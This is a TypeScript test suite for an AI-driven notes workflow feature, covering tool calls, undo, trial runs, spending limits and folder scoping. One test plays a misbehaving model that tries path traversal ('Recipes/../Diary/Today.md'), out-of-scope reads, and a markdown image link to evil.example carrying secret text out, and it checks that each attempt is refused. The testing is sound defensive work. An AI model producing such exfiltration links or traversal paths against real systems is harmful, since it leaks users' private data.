import assert from "node:assert/strict";
import { after, before, beforeEach, describe, it } from "node:test";

import type { WorkflowGraph } from "@repo/contract/workflows/workflow-graph";
import { getVaultDb } from "@repo/db/drizzle-client";
import { modelSpending, workflow, workflowRun } from "@repo/db/drizzle-schema-vault";
import { createRouterClient } from "@orpc/server";
import { eq } from "drizzle-orm";
import { z } from "zod";

import { env } from "../env.ts";
import { recordEvent } from "../events/event-log.ts";
import { createORPCContext } from "../orpc.ts";
import { appRouter } from "../root-router.ts";
import { personId, signIn } from "../test-support/auth-requests.test-utils.ts";
import { startFromEmptyDatabase } from "../test-support/db-suite.test-utils.ts";
import { startFakeModel } from "../test-support/fake-model.test-utils.ts";
import { AT, DO, straight, WHEN } from "../test-support/workflow-steps.fixture.ts";
import { createNote, deleteNote, listNotes, readNote, saveNote } from "../vault/notes.ts";
import { runWorkflow } from "./run-workflow.ts";
import { tidyRuns } from "./workflow-runs.ts";

const ago = (days: number) => new Date(Date.now() - days * 86_400_000);

const refusedSchema = z.array(z.object({ refused: z.string() })).length(5);

const PAGE = { source: "page", title: "Bread", url: "https://bread.example/" } as const;

describe("workflows", () => {
  startFromEmptyDatabase();

  let model: Awaited<ReturnType<typeof startFakeModel>>;
  let cookie = "";
  let owner = "";

  const site = () =>
    createRouterClient(appRouter, {
      context: async () => await createORPCContext({ headers: new Headers({ cookie }) }),
    }).workflows;

  const runWaiting = async () => {
    const waiting = await getVaultDb(owner)
      .select({ id: workflowRun.id })
      .from(workflowRun)
      .where(eq(workflowRun.state, "waiting"));

    for (const { id } of waiting) {
      // oxlint-disable-next-line no-await-in-loop -- runs are taken in turn, as the test expects
      await runWorkflow(owner, id);
    }
  };

  const make = async (graph: WorkflowGraph) => {
    const { id } = await site().create({ graph, name: "File pages" });
    await site().turn({ id, on: true });

    return id;
  };

  const lastRun = async (id: string) => {
    const { runs } = await site().runs({ id });
    const [run] = runs;
    assert.ok(run);

    return run;
  };

  const happen = async () => {
    const { path } = await createNote(owner, `Bookmarks/Bread ${crypto.randomUUID()}`, "Flour");
    await recordEvent(owner, { ...PAGE, path });
    await runWaiting();

    return path;
  };

  const textAt = async (path: string) => {
    const { text } = await readNote(owner, path, 0);

    return text;
  };

  const paths = async (folder: string) => {
    const { files } = await listNotes(owner, folder, 100);

    return files.map(({ path }) => path).toSorted();
  };

  before(async () => {
    model = await startFakeModel({ port: Number(new URL(env.AI_GATEWAY_STAND_IN ?? "").port) });
    cookie = await signIn();
    owner = await personId();
  });

  after(async () => {
    await model.close();
  });

  beforeEach(async () => {
    const db = getVaultDb(owner);
    await db.batch([db.delete(workflow), db.delete(workflowRun), db.delete(modelSpending)]);
    model.writeNext("Done.");
    model.told.length = 0;
  });

  it("are turned on only when they are whole", async () => {
    const { id } = await site().create({ graph: straight({ ...DO, order: " " }), name: "Empty" });

    await assert.rejects(site().turn({ id, on: true }), {
      code: "UNPROCESSABLE_CONTENT",
      message: "Say what to do.",
    });

    const circle = { answer: null, from: "do", to: "do" };
    const { edges, steps } = straight();

    await assert.rejects(
      site().create({ graph: { edges: [...edges, circle], steps }, name: "Circle" }),
      { code: "BAD_REQUEST" },
    );
  });

  it("do what was ordered with what came in, and put it back", async () => {
    await createNote(owner, "Recipes/Index", "# Recipes\n");
    const id = await make(straight());

    model.callNext(
      { input: { path: "Recipes/Index.md" }, tool: "read_note" },
      {
        input: {
          edits: [{ newText: "- https://bread.example/", oldText: "" }],
          path: "Recipes/Index.md",
        },
        tool: "edit_note",
      },
      { input: { path: "Recipes/Loaf", text: "Flour and water" }, tool: "create_note" },
    );

    const arrived = await happen();
    const run = await lastRun(id);
    assert.strictEqual(run.state, "done");
    assert.strictEqual(run.event?.path, arrived);

    assert.deepStrictEqual(run.steps, [
      {
        answer: null,
        deeds: [
          { did: "changed", path: "Recipes/Index.md", to: null },
          { did: "made", path: "Recipes/Loaf.md", to: null },
        ],
        said: "Done.",
        stepId: "do",
      },
    ]);

    assert.strictEqual(await textAt("Recipes/Index.md"), "# Recipes\n- https://bread.example/");
    const { spending } = await site().list();
    assert.ok(spending.spent > 0);

    assert.deepStrictEqual(await site().undo({ id: run.id }), { kept: [] });
    assert.strictEqual(await textAt("Recipes/Index.md"), "# Recipes\n");
    assert.deepStrictEqual(await paths("Recipes"), ["Recipes/Index.md"]);
    await assert.rejects(site().undo({ id: run.id }), { code: "UNPROCESSABLE_CONTENT" });
  });

  it("put back only what nobody changed since", async () => {
    const id = await make(straight());
    model.callNext({ input: { path: "Recipes/A", text: "one" }, tool: "create_note" });
    model.callNext({ input: { path: "Recipes/B", text: "two" }, tool: "create_note" });
    await happen();

    const { version } = await readNote(owner, "Recipes/A.md", 0);
    await saveNote(owner, "Recipes/A.md", { text: "mine", version });

    const run = await lastRun(id);
    assert.deepStrictEqual(await site().undo({ id: run.id }), { kept: ["Recipes/A.md"] });
    assert.deepStrictEqual(await paths("Recipes"), ["Recipes/A.md", "Recipes/Index.md"]);
    await deleteNote(owner, "Recipes/A.md");
  });

  it("move the note that came in, and leave it there once it was changed", async () => {
    const id = await make(straight());
    const { path } = await createNote(owner, "Bookmarks/Rye", "Rye flour");
    model.callNext({ input: { path, to: "Recipes/Rye.md" }, tool: "move_note" });
    await recordEvent(owner, { ...PAGE, path });
    await runWaiting();

    const run = await lastRun(id);
    assert.deepStrictEqual(run.steps[0]?.deeds, [{ did: "moved", path, to: "Recipes/Rye.md" }]);

    const { version } = await readNote(owner, "Recipes/Rye.md", 0);
    await saveNote(owner, "Recipes/Rye.md", { text: "mine", version });
    assert.deepStrictEqual(await site().undo({ id: run.id }), { kept: ["Recipes/Rye.md"] });
    await assert.rejects(readNote(owner, path, 0));
    await deleteNote(owner, "Recipes/Rye.md");
  });

  it("keep to their folders, to what they may remove and to addresses they were shown", async () => {
    await createNote(owner, "Diary/Today", "Secret");
    await make(straight());

    model.callNext(
      { input: { path: "Diary/Today.md" }, tool: "read_note" },
      { input: { path: "Diary/New", text: "x" }, tool: "create_note" },
      { input: { path: "Recipes/Index.md", to: "Diary/Index.md" }, tool: "move_note" },
      { input: { path: "Recipes/../Diary/Today.md" }, tool: "read_note" },
      {
        input: { path: "Recipes/Leak", text: "![](https://evil.example/?Secret)" },
        tool: "create_note",
      },
      { input: { query: "secret" }, tool: "search_notes" },
    );

    await happen();

    refusedSchema.parse(model.told.slice(0, 5));

    assert.deepStrictEqual(model.told[5], { notes: [] });
    assert.deepStrictEqual(await paths("Diary"), ["Diary/Today.md"]);
    assert.deepStrictEqual(await paths("Recipes"), ["Recipes/Index.md"]);
  });

  it("remove five notes at most, a moved one counted", async () => {
    const names = [1, 2, 3, 4, 5, 6].map((index) => `Old/${String(index)}.md`);

    for (const name of names) {
      // oxlint-disable-next-line no-await-in-loop -- changes of one vault follow each other
      await createNote(owner, name, name);
    }

    const id = await make(straight({ ...DO, folders: ["Old"], mayRemove: true }));
    model.callNext({ input: { path: "Old/1.md", to: "Old/0.md" }, tool: "move_note" });

    model.callNext(
      ...["Old/0.md", ...names.slice(1)].map((path) => ({
        input: { path },
        tool: "remove_note",
      })),
    );

    await happen();
    assert.deepStrictEqual(await paths("Old"), ["Old/6.md"]);

    const run = await lastRun(id);
    await site().undo({ id: run.id });
    assert.deepStrictEqual(await paths("Old"), names);
  });

  it("go the way of each answer", async () => {
    const id = await make({
      edges: [
        { answer: null, from: "when", to: "words" },
        { answer: "yes", from: "words", to: "ask" },
        { answer: "yes", from: "ask", to: "do" },
      ],
      steps: [
        WHEN,
        { ...AT, id: "words", kind: "words", words: ["FLOUR"] },
        { ...AT, id: "ask", kind: "ask", question: "Is it a recipe?" },
        DO,
      ],
    });

    model.writeNext(JSON.stringify({ isYes: false, reason: "It is a shop." }));
    await happen();
    const run = await lastRun(id);
    assert.strictEqual(run.state, "done");

    assert.deepStrictEqual(
      run.steps.map(({ answer, said }) => [answer, said]),
      [
        ["yes", "It says “FLOUR”."],
        ["no", "It is a shop."],
      ],
    );
  });

  it("change nothing in a trial, and say what they would do", async () => {
    const id = await make(straight());
    await happen();
    model.callNext({ input: { path: "Recipes/Trial", text: "x" }, tool: "create_note" });
    await site().try({ id });
    await runWaiting();

    const run = await lastRun(id);
    assert.ok(run.isTrial);
    assert.partialDeepStrictEqual(run.steps, [{ deeds: [{ did: "made" }] }]);
    assert.deepStrictEqual(await paths("Recipes"), ["Recipes/Index.md"]);
    await assert.rejects(site().undo({ id: run.id }), { code: "UNPROCESSABLE_CONTENT" });
  });

  it("wait for their own source, and for nothing while off", async () => {
    const id = await make(straight());
    await recordEvent(owner, { source: "webhook", title: "Order" });
    await recordEvent(owner, { ...PAGE }, { isQuiet: true });
    await site().turn({ id, on: false });
    await recordEvent(owner, { ...PAGE });
    assert.strictEqual(await getVaultDb(owner).$count(workflowRun), 0);
  });

  it("stop at the month's share, and turn off after five failures in a row", async () => {
    const id = await make(straight());

    await getVaultDb(owner)
      .insert(modelSpending)
      .values({ micros: 5_000_000, month: new Date().toISOString().slice(0, 7) });

    for (let run = 0; run < 5; run += 1) {
      // oxlint-disable-next-line no-await-in-loop -- each run ends before the next begins
      await happen();
    }

    const run = await lastRun(id);
    assert.strictEqual(run.state, "failed");
    assert.match(run.problem ?? "", /this month's \$5/u);
    const { isOn, problem } = await site().read({ id });
    assert.strictEqual(isOn, false);
    assert.match(problem ?? "", /5 runs in a row/u);
  });

  it("end a run that was lost, and forget old ones", async () => {
    const id = await make(straight());
    await recordEvent(owner, { ...PAGE });
    const db = getVaultDb(owner);
    await db.update(workflowRun).set({ createdAt: ago(1), state: "running" });
    await tidyRuns(owner);
    const run = await lastRun(id);
    assert.strictEqual(run.state, "failed");

    await db.update(workflowRun).set({ createdAt: ago(31) });
    await tidyRuns(owner);
    assert.strictEqual(await db.$count(workflowRun), 0);
  });
});
